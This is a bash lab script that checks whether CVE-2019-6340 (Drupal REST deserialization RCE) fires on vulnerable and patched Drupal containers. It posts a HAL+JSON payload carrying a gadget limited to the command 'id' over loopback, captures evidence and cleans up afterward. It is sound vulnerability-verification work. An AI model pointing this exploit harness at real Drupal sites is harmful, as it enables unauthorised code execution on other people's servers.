#!/usr/bin/env bash
# GĐ4 PREFLIGHT — CVE-2019-6340 impact verification (GĐ4-B).
# ONE POST per state, body = the pilot §23 HAL gadget with command EXACTLY `id`
# (the only authorized RCE: system("id"), D-092/D-103/D-109/D-110/D-111).
# States: 8.6.9 REST-on (expect fire), 8.6.10 REST-on (expect no fire),
#         8.6.9 both-off (expect no route / no fire).
# Snapshot -> probe -> cleanup created node -> verify. Loopback only, no CGI.
set -uo pipefail
ROOT=/home/labtest/gd4-preflight
# shellcheck disable=SC1090
. "$ROOT/secrets.env"
OUT="$ROOT/captures/d6340"
TMP="$ROOT/captures/tmp"
GAD="$ROOT/gadget"
mkdir -p "$OUT" "$TMP" "$GAD"

redact(){
  sed -E \
    -e 's/^(Set-Cookie:[[:space:]]*).*/\1<redacted>/I' \
    -e 's/^(Cookie:[[:space:]]*).*/\1<redacted>/I' \
    -e 's/^(Authorization:[[:space:]]*).*/\1<redacted>/I'
}
dbq(){ # $1 db  $2 sql
  docker exec gd4pf-db mariadb -uroot -p"$LAB_DB_ROOT_PASS" "$1" -N -e "$2"
}
drush8(){ # $1 docroot  ...args
  local doc="$1"; shift
  docker run --rm --network gd4pf-net -w /var/www/html -v "$doc:/var/www/html" drush/drush:8 "$@"
}
state_snapshot(){ # $1 label  $2 db  $3 docroot  $4 outfile
  local label="$1" dbn="$2" doc="$3" out="$4"
  {
    echo "== $label  $(date -u +%FT%TZ)"
    echo -n "core VERSION: "; docker exec "gd4pf-d$label" sh -c "grep -m1 'const VERSION' /var/www/html/core/lib/Drupal.php" 2>/dev/null
    echo -n "module core.extension sha256: "; dbq "$dbn" "SELECT data FROM config WHERE name='core.extension'" | sha256sum | cut -d' ' -f1
    echo "modules (db):"; dbq "$dbn" "SELECT data FROM config WHERE name='core.extension'" | tr ';' '\n' | grep -oE '"(rest|jsonapi|serialization|hal|basic_auth|node|field|link|text|filter|ckeditor)";i:[0-9]+' | sed 's/";i:[0-9]*//; s/"//g' | paste -sd, -
    echo "rest.resource.entity.node:"; dbq "$dbn" "SELECT data FROM config WHERE name='rest.resource.entity.node'"
    echo "field_link configs:"; dbq "$dbn" "SELECT name FROM config WHERE name LIKE '%field_link%' ORDER BY name"
    echo "nodes:"; dbq "$dbn" "SELECT nid,type,title FROM node_field_data ORDER BY nid"
    echo "node__field_link:"; dbq "$dbn" "SELECT entity_id,delta,field_link_uri FROM node__field_link ORDER BY entity_id,delta"
    echo -n "node_revision count: "; dbq "$dbn" "SELECT COUNT(*) FROM node_revision"
    echo -n "marker file /tmp/rq-c1-poc-marker: "; docker exec "gd4pf-d$label" sh -c 'test -e /tmp/rq-c1-poc-marker && echo PRESENT || echo ABSENT'
  } > "$out" 2>&1
  cat "$out"
}

# ---- gadget (command EXACTLY `id`) -------------------------------------------------
cp -f "$ROOT/gen-gadget.php" "$GAD/gen-gadget.php"
docker run --rm --entrypoint php -v "$GAD:/g:ro" wordpress:cli-php7.4 /g/gen-gadget.php id > "$GAD/gadget-id.txt"
sha256sum "$GAD/gadget-id.txt" | tee "$GAD/gadget-id.sha256"
echo -n "gadget bytes: "; wc -c < "$GAD/gadget-id.txt"
echo "gadget prefix: $(head -c 160 "$GAD/gadget-id.txt")"

make_payload(){ # $1 port  $2 outfile
  python3 - "$1" "$GAD/gadget-id.txt" "$2" <<'PY'
import json,sys
port=int(sys.argv[1]); gad=open(sys.argv[2]).read().strip(); out=sys.argv[3]
hal={"_links":{"type":{"href":f"http://127.0.0.1:{port}/rest/type/node/article"}},
     "title":[{"value":"rq-gd4-preflight-node"}],
     "field_link":[{"uri":"http://example.com/rq-gd4","options":gad}]}
open(out,'w').write(json.dumps(hal))
PY
  echo "payload $2: $(wc -c < "$2") bytes  sha256 $(sha256sum "$2" | cut -d' ' -f1)"
}

post_impact(){ # $1 label  $2 port  $3 dir  $4 outprefix
  local label="$1" port="$2" dir="$3" pre="$4"
  local hdr="$TMP/$pre.hdr" body="$TMP/$pre.body" ts
  make_payload "$port" "$TMP/$pre.payload.json"
  ts=$(date -u +%FT%TZ)
  curl -s -m 30 --max-redirs 0 -D "$hdr" -o "$body" -u "admin:$D8_ADMIN_PASS" -X POST \
    -H 'Content-Type: application/hal+json' -H 'Accept: application/hal+json' \
    --data-binary @"$TMP/$pre.payload.json" "http://127.0.0.1:$port/node?_format=hal_json"
  {
    echo "### request"
    echo "$label — ONE POST (gadget command = id)"
    echo "POST /node?_format=hal_json HTTP/1.1"
    echo "Host: 127.0.0.1:$port"
    echo "Authorization: <redacted:basic-auth admin>"
    echo "Content-Type: application/hal+json"
    echo "Accept: application/hal+json"
    echo
    echo "### request body (verbatim)"
    cat "$TMP/$pre.payload.json"; echo
    echo
    echo "### response"
    redact < "$hdr"
    echo
    head -c 200000 "$body"; echo
    echo
    echo "### system(\"id\") evidence — container logs since $ts"
    docker logs --since "$ts" "gd4pf-$dir" 2>&1 | grep -E 'uid=[0-9]+\(|gid=[0-9]+\(' | head -20 || true
    echo "### uid= in HTTP response body?"
    grep -aoE 'uid=[0-9]+\([^)]*\)[[:space:]]+gid=[0-9]+\([^)]*\)' "$body" | head -5 || true
  } > "$OUT/$pre.http.txt"
  rm -f "$hdr" "$body"
  echo "wrote $OUT/$pre.http.txt ($(wc -c < "$OUT/$pre.http.txt") bytes)"
}

cleanup_new_nodes(){ # $1 label $2 db $3 docroot $4 pre-snapshot-file
  local label="$1" dbn="$2" doc="$3" pre="$4"
  local nids nid
  nids=$(dbq "$dbn" "SELECT nid FROM node_field_data WHERE title LIKE 'rq-gd4-%'")
  for nid in $nids; do
    echo "deleting node $nid"
    drush8 "$doc" -y php-eval "\\Drupal\\node\\Entity\\Node::load($nid)->delete();" 2>&1 | tail -2
  done
  # also remove any revision orphaned by a partially-created node
  local after
  after=$(dbq "$dbn" "SELECT nid,type,title FROM node_field_data ORDER BY nid")
  echo "== nodes after cleanup =="; printf '%s\n' "$after"
  local pre_nodes post_nodes
  pre_nodes=$(sed -n '/^nodes:/,/^node__field_link:/p' "$pre" | sed '1d;$d')
  post_nodes="$after"
  if [ "$pre_nodes" = "$post_nodes" ]; then echo "NODE_ROWS_RESTORED: YES"; else echo "NODE_ROWS_RESTORED: NO"; fi
  echo -n "marker-like titles left: "; dbq "$dbn" "SELECT COUNT(*) FROM node_field_data WHERE title LIKE 'rq-gd4-%'"
  echo -n "marker file left: "; docker exec "gd4pf-d$label" sh -c 'test -e /tmp/rq-c1-poc-marker && echo PRESENT || echo ABSENT'
}

# ================================================================ 8.6.9 REST-on
state_snapshot 869 gd4_d869 /home/labtest/gd4-preflight/drupal/d869 "$OUT/6340-869-00-pre-state.txt"
# admin basic-auth sanity (read-only GET)
curl -s -m 15 -o "$TMP/869-auth.body" -w '%{http_code}' -u "admin:$D8_ADMIN_PASS" \
  -H 'Accept: application/hal+json' "http://127.0.0.1:19221/node/1?_format=hal_json" > "$TMP/869-auth.code"
echo "869 basic-auth GET /node/1 -> $(cat "$TMP/869-auth.code") body=$(head -c 120 "$TMP/869-auth.body")"
post_impact "8.6.9 REST-on :19221" 19221 d869 "6340-869-01-rest-on-impact"
state_snapshot 869 gd4_d869 /home/labtest/gd4-preflight/drupal/d869 "$OUT/6340-869-02-post-state.txt"
cleanup_new_nodes 869 gd4_d869 /home/labtest/gd4-preflight/drupal/d869 "$OUT/6340-869-00-pre-state.txt" | tee "$OUT/6340-869-03-cleanup.txt"

# supporting: empty {} body on the collection route (expect 422 "type link relation")
ts=$(date -u +%FT%TZ)
curl -s -m 15 -D "$TMP/e.hdr" -o "$TMP/e.body" -u "admin:$D8_ADMIN_PASS" -X POST \
  -H 'Content-Type: application/hal+json' -H 'Accept: application/hal+json' --data-binary '{}' \
  "http://127.0.0.1:19221/node?_format=hal_json"
{ echo "### request"; echo "POST /node?_format=hal_json with body {} (no gadget, no state change expected)";
  echo "Authorization: <redacted>"; echo; echo "### response"; redact < "$TMP/e.hdr"; echo; head -c 4000 "$TMP/e.body"; echo;
  echo "### logs since $ts (uid= must be absent)"; docker logs --since "$ts" gd4pf-d869 2>&1 | grep -E 'uid=[0-9]+\(' | head -3 || true; } \
  > "$OUT/6340-869-04-empty-body-probe.http.txt"
echo "wrote 6340-869-04-empty-body-probe.http.txt"

# ================================================================ 8.6.9 both-off
cp "$OUT/6340-869-00-pre-state.txt" "$TMP/869-pre-modules.txt"
echo "== uninstall rest (jsonapi absent) =="
drush8 /home/labtest/gd4-preflight/drupal/d869 -y pm-uninstall rest 2>&1 | tail -3
drush8 /home/labtest/gd4-preflight/drupal/d869 -y cr 2>&1 | tail -2
state_snapshot 869 gd4_d869 /home/labtest/gd4-preflight/drupal/d869 "$OUT/6340-869-05-both-off-state.txt"
post_impact "8.6.9 both-off :19221" 19221 d869 "6340-869-06-both-off-impact"
state_snapshot 869 gd4_d869 /home/labtest/gd4-preflight/drupal/d869 "$OUT/6340-869-07-both-off-post-state.txt"
cleanup_new_nodes 869 gd4_d869 /home/labtest/gd4-preflight/drupal/d869 "$OUT/6340-869-05-both-off-state.txt" | tee "$OUT/6340-869-08-both-off-cleanup.txt"

# restore REST-on (pilot §23 state (i))
echo "== restore REST-on =="
drush8 /home/labtest/gd4-preflight/drupal/d869 -y pm-enable rest serialization hal basic_auth 2>&1 | tail -3
drush8 /home/labtest/gd4-preflight/drupal/d869 -y php-eval '
$c=\Drupal::configFactory()->getEditable("rest.resource.entity.node");
$c->setData(["langcode"=>"en","status"=>true,
  "dependencies"=>["module"=>["basic_auth","hal","node"]],
  "id"=>"entity.node","plugin_id"=>"entity:node","granularity"=>"resource",
  "configuration"=>["methods"=>["GET","POST","PATCH","DELETE"],
                    "formats"=>["hal_json"],"authentication"=>["basic_auth"]]])->save();
echo "rest.resource.entity.node configured", PHP_EOL;' 2>&1 | tail -2
drush8 /home/labtest/gd4-preflight/drupal/d869 -y cr 2>&1 | tail -2
state_snapshot 869 gd4_d869 /home/labtest/gd4-preflight/drupal/d869 "$OUT/6340-869-09-restored-state.txt"

# ================================================================ 8.6.10 REST-on (fixed)
state_snapshot 8610 gd4_d8610 /home/labtest/gd4-preflight/drupal/d8610 "$OUT/6340-8610-00-pre-state.txt"
curl -s -m 15 -o "$TMP/8610-auth.body" -w '%{http_code}' -u "admin:$D8_ADMIN_PASS" \
  -H 'Accept: application/hal+json' "http://127.0.0.1:19222/node/1?_format=hal_json" > "$TMP/8610-auth.code"
echo "8610 basic-auth GET /node/1 -> $(cat "$TMP/8610-auth.code") body=$(head -c 120 "$TMP/8610-auth.body")"
post_impact "8.6.10 REST-on (fixed) :19222" 19222 d8610 "6340-8610-01-rest-on-impact"
state_snapshot 8610 gd4_d8610 /home/labtest/gd4-preflight/drupal/d8610 "$OUT/6340-8610-02-post-state.txt"
cleanup_new_nodes 8610 gd4_d8610 /home/labtest/gd4-preflight/drupal/d8610 "$OUT/6340-8610-00-pre-state.txt" | tee "$OUT/6340-8610-03-cleanup.txt"

# global marker / DB sweep
{
  echo "== global marker sweep $(date -u +%FT%TZ) =="
  for d in gd4_d758 gd4_d759 gd4_d869 gd4_d8610 gd4_wp570 gd4_wp571 gd4_wp500 gd4_wp501; do
    echo -n "$d marker titles: "; dbq "$d" "SELECT COUNT(*) FROM node_field_data WHERE title LIKE 'rq-gd4-%'" 2>/dev/null || echo n/a
  done
  for c in gd4pf-d758 gd4pf-d759 gd4pf-d869 gd4pf-d8610; do
    echo -n "$c /tmp/rq-c1-poc-marker: "; docker exec "$c" sh -c 'test -e /tmp/rq-c1-poc-marker && echo PRESENT || echo ABSENT'
  done
} > "$OUT/6340-99-marker-sweep.txt" 2>&1
cat "$OUT/6340-99-marker-sweep.txt"
rm -f "$TMP"/*.body "$TMP"/*.hdr "$TMP"/*.code
echo "D8 CAPTURE DONE"
